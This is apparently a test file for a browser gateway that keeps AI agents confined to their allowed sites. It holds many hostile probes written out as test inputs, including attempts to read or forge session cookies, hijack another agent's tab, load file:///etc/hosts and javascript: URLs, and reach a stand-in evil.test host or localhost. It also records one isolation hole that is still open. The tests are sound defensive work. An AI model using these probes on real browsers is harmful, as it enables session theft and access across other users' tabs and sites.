  await A.call("browser_evaluate", { function: "async () => { try { await fetch('http://id.test/home?from=one',{mode:'no-cors'}) } catch {} }" }); // a site of the other agent, by script
  expect(hostHits("evil.test")).toEqual([]);
  expect(hostHits("id.test").filter((q) => q.path.includes("from=one"))).toEqual([]);
  x = await B.call("browser_evaluate", { function: "() => document.images[0].naturalWidth" });
  expect(x.text).toMatch(/\b20\b/); // the picture from the helper host loads in the page
  expect(refused(await B.call("browser_navigate", { url: "http://pics.test/" }))).toBe(true); // but a helper host is no page
  for (const u of [`http://127.0.0.1:${local.port}/`, `http://localhost:${local.port}/`, `http://[::1]:${local.port}/`, `http://2130706433:${local.port}/`, `http://me.test:${local.port}/`, `http://127.0.0.1:${srv.port}/api/v1/agents`]) {
    x = await B.call("browser_navigate", { url: u });
    expect([u, /LOCAL SERVICE/.test(x.text)]).toEqual([u, false]);
  }
  expect(localHits).toBe(0); expect(srvHits).toBe(0);
}, T);

test.skipIf(!pw)("part 3: a site that only the other agent may use, and a 'sign in with' page where the owner is asked", async () => {
  let x = await A.call("browser_navigate", { url: "http://id.test/home" });
  expect(refused(x)).toBe(true); expect(hostHits("id.test")).toEqual([]);
  x = await B.call("browser_navigate", { url: "http://id.test/home" }); // sent on to /authorize: stopped there
  expect(refused(x)).toBe(true);
  expect(hostHits("id.test").map((q) => q.path)).toEqual(["/home"]);
  expect(asked).toEqual([{ agent: two.id, browser: "work", address: "id.test/authorize" }]);
}, T);

test.skipIf(!pw)("part 3: no disguise, no file or Chrome page, no cookie call, no other tab, no empty profile", async () => {
  await B.call("browser_navigate", { url: "http://shop.test/account?who=two" });
  for (const [m, p] of [["Emulation.setUserAgentOverride", { userAgent: "x" }], ["Emulation.setAutomationOverride", { enabled: false }]] as const) expect([m, refused(await cdpCall(B, m, p))]).toEqual([m, true]);
  expect((await B.call("browser_evaluate", { function: "() => String(navigator.webdriver)" })).text).toMatch(/"true"/);
  for (const u of ["file:///etc/hosts", "chrome://version", "view-source:http://shop.test/", "data:text/html,<b>x</b>", "javascript:alert(1)"]) expect([u, (await B.call("browser_navigate", { url: u })).ok]).toEqual([u, false]);
  await B.call("browser_navigate", { url: "http://shop.test/account?who=two" });
  let x = await B.call("browser_cookie_list"); expect(x.ok && /sid/.test(x.text)).toBe(false);
  x = await code(B, "async (page) => (await page.context().cookies()).map(c => c.name + '=' + c.value)"); expect(refused(x)).toBe(true);
  x = await B.call("browser_cookie_set", { name: "sid", value: "forged", domain: "shop.test", path: "/" }); expect(x.ok).toBe(false);
  for (const m of ["Network.getCookies", "Network.getAllCookies", "Network.setCookie", "Network.deleteCookies", "Network.clearBrowserCookies", "Storage.getCookies", "Storage.setCookies", "Storage.clearDataForOrigin", "Target.exposeDevToolsProtocol", "Page.setDownloadBehavior", "Extensions.loadUnpacked", "Tracing.start", "Future.newCall"]) expect([m, refused(await cdpCall(B, m, { cookies: [], targetId: "x", bindingName: "x", behavior: "deny", path: "/tmp", origin: "http://shop.test", storageTypes: "all", name: "sid", url: "http://shop.test/" }))]).toEqual([m, true]);
  x = await code(B, "async (page) => { const s = await page.context().newCDPSession(page), got = []; for (const e of ['Network.requestWillBeSentExtraInfo','Network.responseReceivedExtraInfo','Network.requestWillBeSent','Network.responseReceived']) s.on(e, (p) => got.push(JSON.stringify(p))); await s.send('Network.enable'); await page.reload(); await page.waitForTimeout(400); return { events: got.length, sid: got.some((g) => /sid=/.test(g)) } }");
  expect(x.text).toMatch(/"sid": ?false/); expect(x.text).not.toMatch(/"events": ?0\b/);
  x = await B.call("browser_tabs", { action: "list" }); expect(x.text).toContain("who=two"); expect(x.text).not.toContain("who=one");
  const hidden = ((await (await h.holderOf("work").use("peek")).cdp.send("Target.getTargets")).targetInfos as { targetId: string; url: string }[]).find((t) => /who=one/.test(t.url))!.targetId; h.holderOf("work").view();
  x = await code(B, `async (page) => { const b = await page.context().browser().newBrowserCDPSession(); const all = (await b.send('Target.getTargets')).targetInfos.map(t => t.url); let into; try { await b.send('Target.attachToTarget', { targetId: '${hidden}', flatten: true }); into = 'ATTACHED' } catch (e) { into = e.message } let shut; try { await b.send('Target.closeTarget', { targetId: '${hidden}' }); shut = 'CLOSED' } catch (e) { shut = e.message } return { all, into, shut } }`);
  const res = x.text.split("### Ran")[0]!; expect(res).not.toMatch(/who=one|ATTACHED|CLOSED/); expect(res).toMatch(/no such tab/);
  x = await code(B, 'async (page) => { await page.context().browser().newContext(); return "NEW" }'); expect(x.text).not.toContain('"NEW"');
  expect((await A.call("browser_snapshot")).text).toContain("Orders"); // agent-one still works after all this
}, 90_000);

// ======================= more ways past the gate, with a plain CDP client =======================

test("root msg 18933: a start tab with an open page gets no detach, destroyed or crash event when a second tab opens and navigates", async () => {
  const c = await raw(one.token, FAKE); await c.send("Target.getTargets");
  const sessionOf = (id: string) => c.events.find((e) => e.method === "Target.attachedToTarget" && e.params.targetInfo.targetId === id)?.params.sessionId as string;
  // tab 0: the start tab, an open page
  const r0 = await c.send("Target.createTarget", { url: "about:blank" }); const t0 = r0.result!.targetId as string;
  await until(() => !!sessionOf(t0), 5000, "tab 0 attached"); const s0 = sessionOf(t0);
  expect((await c.send("Page.navigate", { url: "https://www.amazon.nl/" }, s0)).error).toBeUndefined();
  fake.tell({ method: "Page.frameNavigated", sessionId: `G-${t0}`, params: { frame: { id: "main", url: "https://www.amazon.nl/" } } });
  // tab 1: a second tab of the same agent, then it navigates to a granted site
  const r1 = await c.send("Target.createTarget", { url: "about:blank" }); const t1 = r1.result!.targetId as string;
  await until(() => !!sessionOf(t1), 5000, "tab 1 attached"); const s1 = sessionOf(t1);
  expect((await c.send("Page.navigate", { url: "https://shop.test/" }, s1)).error).toBeUndefined();
  fake.tell({ method: "Page.frameNavigated", sessionId: `G-${t1}`, params: { frame: { id: "main", url: "https://shop.test/" } } });
  await Bun.sleep(300);
  // tab 0 hears of nothing that ends it, and the gate never closes it
  const ends = c.events.filter((e) => ["Target.detachedFromTarget", "Inspector.targetCrashed", "Target.targetDestroyed", "Target.targetCrashed"].includes(e.method ?? "") && (e.sessionId === s0 || e.params?.targetId === t0 || e.params?.sessionId === s0));
  expect(ends).toEqual([]);
  expect(fake.sent.some((x) => x.method === "Target.closeTarget" && x.params.targetId === t0)).toBe(false);
  expect(fake.sent.some((x) => x.method === "Page.navigate" && x.sessionId === `G-${t0}` && x.params.url === "about:blank")).toBe(false);
  // and tab 0 still answers its own calls
  expect((await c.send("Runtime.evaluate", { expression: "1" }, s0)).error).toBeUndefined();
  c.close();
});

test.skipIf(!chrome)("root msg 18933, real Chrome: a start tab on a granted page answers after a second tab opens and navigates", async () => {
  const c = await raw(one.token), t0 = await c.tab("http://shop.test/blank");
  const t1 = await c.tab("about:blank");
  await c.nav(t1.sessionId, "http://shop.test/blank");
  await Bun.sleep(500);
  expect(await c.js(t0.sessionId, "document.title")).toBeDefined();
  expect(c.events.filter((e) => ["Target.detachedFromTarget", "Inspector.targetCrashed", "Target.targetCrashed"].includes(e.method ?? "") && (e.sessionId === t0.sessionId || e.params?.targetId === t0.targetId))).toEqual([]);
  c.close();
}, 30_000);

test.skipIf(!chrome)("root msg 18937, real Chrome: a start tab on an open https page keeps its page when a second tab navigates to a granted page", async () => {
  const c = await raw(one.token), t0 = await c.tab("about:blank");
  await c.nav(t0.sessionId, "https://amzn.test/set");
  for (let i = 0; i < 60 && (await c.js(t0.sessionId, "document.title")) !== "Open page"; i++) await Bun.sleep(250);
  await Bun.sleep(500);
  expect(await c.js(t0.sessionId, "document.title")).toBe("Open page");
  const t1 = await c.tab("about:blank");
  await c.nav(t1.sessionId, "http://shop.test/blank");
  await Bun.sleep(800);
  expect(await c.js(t0.sessionId, "document.title")).toBe("Open page"); // still alive
  expect(c.events.filter((e) => ["Target.detachedFromTarget", "Inspector.targetCrashed", "Target.targetCrashed"].includes(e.method ?? "") && (e.sessionId === t0.sessionId || e.params?.targetId === t0.targetId))).toEqual([]);
  c.close();
}, 40_000);

test.skipIf(!chrome)("a call that is not on the list is refused, also one that Chrome adds later, at the root and in a tab", async () => {
  const c = await raw(one.token), t = await c.tab("http://shop.test/blank");
  for (const m of ["Browser.close", "Browser.crash", "Browser.grantPermissions", "Browser.setPermission", "Target.createBrowserContext", "Target.disposeBrowserContext", "Target.exposeDevToolsProtocol", "Target.setRemoteLocations", "Storage.getCookies", "SystemInfo.getInfo", "Tracing.start", "Future.newCall", "Target.sendMessageToTarget"]) {
    const r = await c.send(m, { browserContextId: "x", targetId: t.targetId, permissions: [], permission: { name: "geolocation" }, setting: "granted", bindingName: "x", locations: [], message: "{}" });
    expect([m, r.error?.message ?? "ALLOWED"]).toEqual([m, expect.stringMatching(/agentnet/)]);
  }
  for (const m of ["Network.getAllCookies", "Network.getCookies", "Network.setCookies", "Storage.getCookies", "Page.setDownloadBehavior", "DOM.setFileInputFiles", "Emulation.setUserAgentOverride", "Network.setUserAgentOverride", "Emulation.setAutomationOverride", "Target.attachToTarget", "Target.createTarget", "Target.setDiscoverTargets", "Browser.getVersion", "Page.close", "Page.crash", "HeapProfiler.enable", "Debugger.enable", "Future.newCall", "Target.attachToBrowserTarget",
    "Page.setSPCTransactionMode", "Page.setRPHRegistrationMode", "Page.futureCall", "Runtime.futureCall", "DOM.futureCall", "Input.futureCall", "Emulation.futureCall", "Fetch.futureCall", "IO.futureCall", "Log.futureCall", "CSS.futureCall"]) {
    const r = await c.send(m, { targetId: t.targetId, url: "http://evil.test/", userAgent: "x", enabled: false, behavior: "allow", files: ["/etc/hosts"], cookies: [] }, t.sessionId);
    expect([m, r.error?.message ?? "ALLOWED"]).toEqual([m, expect.stringMatching(/agentnet/)]);
  }
  const r = await c.send("Fetch.continueRequest", { requestId: "x", url: "http://id.test/home" }, t.sessionId); // a paused request may not be moved to another address
  expect(r.error?.message).toMatch(/agentnet/);
  expect(await c.js(t.sessionId, "document.title")).toBe("Plain"); // the line still works
  c.close();
}, T);

test.skipIf(!chrome)("by redirect, popup, iframe and odd addresses, an agent reaches no site outside its own list", async () => {
  const c = await raw(one.token), t = await c.tab("http://shop.test/blank"), from = hits.length;
  for (const u of ["http://shop.test/go?to=http://evil.test/r", "http://shop.test/go?to=http://id.test/home", "http://shop.test@evil.test/", "http://xn--shp-ted.test/", "http://evil.test\\@shop.test/", "http://EVIL.test/", "http://shop.test./", `http://shop.test:${local.port}@evil.test/`])
    await c.nav(t.sessionId, u);
  await c.nav(t.sessionId, "http://shop.test/blank");
  for (const o of ["'http://id.test/home?pop=1'", "'http://id.test/home?pop=2', '_blank', 'noopener'", "'http://evil.test/pop'", "'http://shop.test/blank?pop=mine'"]) await c.js(t.sessionId, `window.open(${o}); 1`); // one gesture each
  await Bun.sleep(600);
  for (const u of ["data:text/html,<b>x</b>", "blob:http://id.test/x", "view-source:http://shop.test/", "file:///etc/hosts", "chrome://version", "javascript:alert(1)", "about:srcdoc", "http://id.test/home"])
    expect([u, (await c.send("Page.navigate", { url: u }, t.sessionId)).error?.message]).toEqual([u, expect.stringMatching(/agentnet/)]);
  await c.nav(t.sessionId, "http://shop.test/frame?src=http://id.test/home?frame=1");
  await c.nav(t.sessionId, "http://shop.test/frame?src=http://evil.test/frame");
  await c.nav(t.sessionId, "http://shop.test/frame?src=http://shop.test/blank?frame=ok");
  await c.js(t.sessionId, "document.querySelector('iframe').src = 'http://id.test/home?frame=2'; 1"); await Bun.sleep(500);
  await c.js(t.sessionId, "location = 'data:text/html,<title>data</title>'; 1"); await Bun.sleep(300);
  expect(await c.js(t.sessionId, "location.protocol")).toBe("http:");
  await c.js(t.sessionId, "location = URL.createObjectURL(new Blob(['<title>blob</title><img src=http://evil.test/blob>'], { type: 'text/html' })); 1"); await Bun.sleep(400); // blob: of its own site: still its own origin
  await c.nav(t.sessionId, "http://shop.test/blank");
  expect(await c.js(t.sessionId, "location.protocol")).toBe("http:");
  const got = hits.slice(from);
  expect(got.filter((x) => x.host !== "shop.test" && x.host !== "pics.test")).toEqual([]);
  expect(got.some((x) => x.path === "/blank?frame=ok")).toBe(true); // a frame on its own list loads
  // the popup to its own site is its own tab; the other agent never sees it
  const mineNow = ((await c.send("Target.getTargets")).result!.targetInfos as { url: string }[]).map((x) => x.url);
  expect(mineNow.some((u) => u.includes("pop=mine"))).toBe(true);
  const d = await raw(two.token);
  expect(((await d.send("Target.getTargets")).result!.targetInfos as { url: string }[]).some((x) => /pop=mine|blank/.test(x.url))).toBe(false);
  d.close(); c.close();
}, T);

test.skipIf(!chrome)("a page's own WebSocket, WebRTC, service worker and download reach nothing outside the list", async () => {
  const c = await raw(one.token), t = await c.tab("http://shop.test/blank"), from = hits.length;
  await c.js(t.sessionId, `Promise.all(['ws://evil.test/ws', 'ws://127.0.0.1:${local.port}/', 'ws://me.test:${local.port}/', 'wss://evil.test/ws'].map(u => new Promise(r => { const s = new WebSocket(u); s.onopen = () => r('OPEN ' + u); s.onerror = () => r('no'); setTimeout(() => r('timeout'), 2000) })))`);
  const rtc = await c.js(t.sessionId, `(async () => { const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:${(udp.address() as { port: number }).port}' }, { urls: 'turn:127.0.0.1:${(tcp.address() as { port: number }).port}?transport=tcp', username: 'u', credential: 'c' }] }); p.createDataChannel('x'); await p.setLocalDescription(await p.createOffer()); await new Promise(r => setTimeout(r, 2500)); const types = (p.localDescription.sdp.match(/typ \\w+/g) || []); p.close(); return types.join(',') })()`);
  expect(udpGot).toEqual([]); expect(tcpGot).toBe(0);
  expect(String(rtc)).not.toMatch(/typ host/); // no address of this computer leaks to the page
  await c.nav(t.sessionId, "http://shop.test/sw.html"); await Bun.sleep(2500);
  expect(String(await c.js(t.sessionId, "document.title"))).toBe("SW registered");
  expect(((await c.send("Target.getTargets")).result!.targetInfos as { type: string }[]).some((x) => x.type === "service_worker")).toBe(false); // not the agent's to drive
  expect(hits.slice(from).some((x) => x.path === "/from-sw-own")).toBe(true); // the worker runs, and reaches its own site
  const watch = await h.holderOf("work").use("download-watch"), seen: string[] = [], off = watch.cdp.on((m) => { if (m.method?.startsWith("Browser.download")) seen.push(`${m.method} ${(m.params as { state?: string }).state ?? ""}`); });
  await c.nav(t.sessionId, "http://shop.test/dl"); await Bun.sleep(1000); off(); watch.release();
  expect(seen.some((x) => /downloadWillBegin/.test(x))).toBe(true); // the download was asked for ...
  expect(seen.some((x) => /canceled/.test(x))).toBe(true); expect(seen.some((x) => /completed/.test(x))).toBe(false); // ... and refused
  expect(hits.slice(from).filter((x) => x.host !== "shop.test")).toEqual([]);
  expect(localHits).toBe(0);
  c.close();
}, T);

test.skipIf(!chrome)("no cookie value reaches an agent in network events or answers", async () => {
  const c = await raw(two.token), t = await c.tab("http://shop.test/blank");
  await c.send("Network.enable", {}, t.sessionId); const from = c.events.length;
  await c.nav(t.sessionId, "http://shop.test/account?who=raw"); await Bun.sleep(300);
  const ev = c.events.slice(from).filter((e) => e.method.startsWith("Network."));
  expect(ev.length).toBeGreaterThan(2);
  const sid = [...sess.keys()];
  for (const e of ev) for (const k of sid) expect(JSON.stringify(e)).not.toContain(k);
  expect(JSON.stringify(ev)).not.toMatch(/"(cookie|set-cookie)"/i);
  c.close();
}, T);

test.skipIf(!chrome)("an agent's own interception cannot answer a page of another site in its tab", async () => {
  const c = await raw(one.token), t = await c.tab("http://shop.test/blank");
  await c.send("Fetch.enable", { patterns: [{ urlPattern: "*", resourceType: "Document" }] }, t.sessionId);
  const from = c.events.length;
  await c.js(t.sessionId, "location = 'http://id.test/fake'; 1"); await Bun.sleep(600);
  for (const e of c.events.slice(from).filter((x) => x.method === "Fetch.requestPaused")) // if the gate let it come this far, answer it with a page of our own
    await c.send("Fetch.fulfillRequest", { requestId: e.params.requestId, responseCode: 200, body: btoa("<title>FAKE</title><script>document.title='FAKE '+location.host</script>") }, t.sessionId);
  await Bun.sleep(400);
  expect(String(await c.js(t.sessionId, "document.title"))).not.toMatch(/FAKE id\.test/);
  expect(c.events.slice(from).some((x) => x.method === "Fetch.requestPaused" && /id\.test/.test(x.params.request.url))).toBe(false); // the gate stops it before the agent hears of it
  // its own page, answered with a redirect to the other site: the next hop is stopped the same way
  const at = c.events.length, hitsFrom = hits.length;
  void c.send("Page.navigate", { url: "http://shop.test/blank?hop=1" }, t.sessionId); await Bun.sleep(500);
  expect(c.events.slice(at).some((x) => x.method === "Fetch.requestPaused" && /hop=1/.test(x.params.request.url))).toBe(true); // its own page: the agent may answer it
  for (const e of c.events.slice(at).filter((x) => x.method === "Fetch.requestPaused" && /hop=1/.test(x.params.request.url)))
    await c.send("Fetch.fulfillRequest", { requestId: e.params.requestId, responseCode: 302, responseHeaders: [{ name: "Location", value: "http://id.test/hop" }], body: "" }, t.sessionId);
  await Bun.sleep(500);
  for (const e of c.events.slice(at).filter((x) => x.method === "Fetch.requestPaused" && /id\.test/.test(x.params.request.url)))
    await c.send("Fetch.fulfillRequest", { requestId: e.params.requestId, responseCode: 200, body: btoa("<script>document.title='FAKE '+location.host</script>") }, t.sessionId);
  await Bun.sleep(300);
  expect(String(await c.js(t.sessionId, "document.title"))).not.toMatch(/FAKE id\.test/);
  expect(hits.slice(hitsFrom).filter((x) => x.host === "id.test")).toEqual([]);
  c.close();
}, T);

test.skipIf(!chrome)("a drag with files from this computer is refused; a plain drag and drop works", async () => {
  const c = await raw(one.token), t = await c.tab("http://shop.test/drop");
  for (const files of [["/etc/hosts"], "/etc/hosts", [""]]) {
    const r = await c.send("Input.dispatchDragEvent", { type: "dragEnter", x: 50, y: 50, data: { items: [], files, dragOperationsMask: 1 } }, t.sessionId);
    expect(r.error?.message).toMatch(/agentnet/);
  }
  for (const type of ["dragEnter", "dragOver", "drop"]) {
    const r = await c.send("Input.dispatchDragEvent", { type, x: 50, y: 50, data: { items: [{ mimeType: "text/plain", data: "hello" }], dragOperationsMask: 1 } }, t.sessionId);
    expect([type, r.error]).toEqual([type, undefined]);
  }
  await Bun.sleep(200);
  expect(await c.js(t.sessionId, "document.title")).toBe("DROP hello 0");
  c.close();
}, T);

test.skipIf(!chrome)("a popup whose opener closes at once is not left behind", async () => {
  const c = await raw(one.token), t = await c.tab("http://shop.test/blank");
  const peek = await h.holderOf("work").use("peek-orphan"), urls = async () => ((await peek.cdp.send("Target.getTargets")).targetInfos as { url: string }[]).map((x) => x.url);
  void c.send("Runtime.evaluate", { expression: "window.open('http://shop.test/blank?orphan=1'); 1", userGesture: true }, t.sessionId);
  void c.send("Target.closeTarget", { targetId: t.targetId });
  await Bun.sleep(1000); c.close(); await Bun.sleep(800);
  expect((await urls()).filter((u) => u.includes("orphan=1"))).toEqual([]);
  peek.release();
}, T);

test.skipIf(!chrome)("a dedicated worker in an agent's tab reaches the agent's sites only, not another site of the browser's list", async () => {
  const c = await raw(one.token), t = await c.tab("http://shop.test/blank"), from = hits.length;
  const r = await c.js(t.sessionId, `new Promise(r => { const w = new Worker(URL.createObjectURL(new Blob(["Promise.allSettled([fetch('http://id.test/from-worker',{mode:'no-cors'}),fetch('http://shop.test/blank?from-worker-own=1')]).then(x=>postMessage(x.map(y=>y.status).join(',')))"]))); w.onmessage = e => r(e.data); setTimeout(() => r('timeout'), 4000) })`);
  expect(String(r)).toBe("rejected,fulfilled");
  expect(hits.slice(from).some((x) => x.path === "/blank?from-worker-own=1")).toBe(true);
  expect(hits.slice(from).filter((x) => x.host === "id.test")).toEqual([]);
  c.close();
}, T);

test.skipIf(!chrome)("a page's WebSocket reaches the agent's own site; one off the browser's list is refused", async () => {
  const c = await raw(one.token), t = await c.tab("http://shop.test/blank"), from = wsHits.length;
  const r = await c.js(t.sessionId, `Promise.all(['ws://shop.test/ws', 'ws://evil.test/ws'].map(u => new Promise(r => { const s = new WebSocket(u); s.onopen = () => r('OPEN ' + u); s.onerror = () => r('no ' + u); setTimeout(() => r('timeout ' + u), 2500) })))`);
  expect(wsHits.slice(from)).toEqual(["shop.test"]);
  expect(r).toEqual(["OPEN ws://shop.test/ws", "no ws://evil.test/ws"]);
  c.close();
}, T);
// Stays open: Chrome's Fetch and its blocked URLs (both forms) do not see a WebSocket, and the way out serves the whole browser, so a page
// of agent one reaches a site of the browser's list that only agent two may use (measured: ws://id.test opened). Cookies of that site go
// with it only where they are SameSite=None.
test.todo("a page's WebSocket to another site of the browser's list (not the agent's own) is refused");

test.skipIf(!chrome)("the address where an agent's tab lands goes to one hook (job 3 checks the sign-in there)", async () => {
  const got: string[] = []; gate.onLanded((browser, url) => got.push(`${browser} ${url}`));
  const c = await raw(one.token), t = await c.tab("http://shop.test/blank?landed=1");
  await c.nav(t.sessionId, "http://shop.test/frame?src=http://shop.test/blank?landed=frame"); await Bun.sleep(300);
  gate.onLanded(null); c.close();
  expect(got).toContain("work http://shop.test/blank?landed=1");
  expect(got).toContain("work http://shop.test/frame?src=http://shop.test/blank?landed=frame");
  expect(got).not.toContain("work http://shop.test/blank?landed=frame"); // the top frame only
}, T);

// ======================= the life of an agent's line =======================

test.skipIf(!chrome)("an agent that loses its line leaves no tab behind, and its lease ends", async () => {
  const c = await raw(one.token), t = await c.tab("http://shop.test/blank?leave=1");
  const peek = await h.holderOf("work").use("peek2"), urls = async () => ((await peek.cdp.send("Target.getTargets")).targetInfos as { url: string }[]).map((x) => x.url);
  expect((await urls()).some((u) => u.includes("leave=1"))).toBe(true);
  expect(h.holderOf("work").view().agents).toContain("gate-one");
  c.ws.close(); await Bun.sleep(800);
  expect((await urls()).some((u) => u.includes("leave=1"))).toBe(false);
  peek.release();
  void t;
}, T);

test.skipIf(!chrome)("the owner takes an agent's access away at once, and gives it back", async () => {
  const c = await raw(two.token); await c.tab("http://shop.test/blank?stop=1");
  gate.stopAgent(two.id, "work");
  expect(h.holderOf("work").view().agents).not.toContain("gate-two"); // its lease ends at once, not on the close event
  await until(() => !!c.closed(), 3000, "closed line");
  expect(c.closed()!.code).toBe(1008);
  expect(await upgradeStatus("/browsers/work/cdp", `Bearer ${two.token}`)).toBe(403);
  gate.allowAgent(two.id, "work");
  const d = await raw(two.token); expect((await d.send("Target.getTargets")).error).toBeUndefined(); d.close();
}, T);

test.skipIf(!chrome)("a way out that is down lets the browser reach nothing; the next start has a way out again", async () => {
  const c = await raw(one.token), t = await c.tab("http://shop.test/blank"), from = hits.length;
  w.closeWayOut("work");
  await c.nav(t.sessionId, "http://shop.test/account?who=down"); await c.js(t.sessionId, "fetch('http://shop.test/blank?down=2').catch(()=>0)");
  expect(hits.slice(from)).toEqual([]);
  await h.holderOf("work").sleep(); // the browser ends: the agent's line closes with it
  await until(() => !!c.closed(), 3000, "closed line"); expect(c.closed()!.code).toBe(1012);
  const d = await raw(one.token), u = await d.tab("http://shop.test/account?who=again");
  expect(String(await d.js(u.sessionId, "document.title"))).toBe("Account again"); // awake, through a new way out, still signed in
  d.close();
}, T);
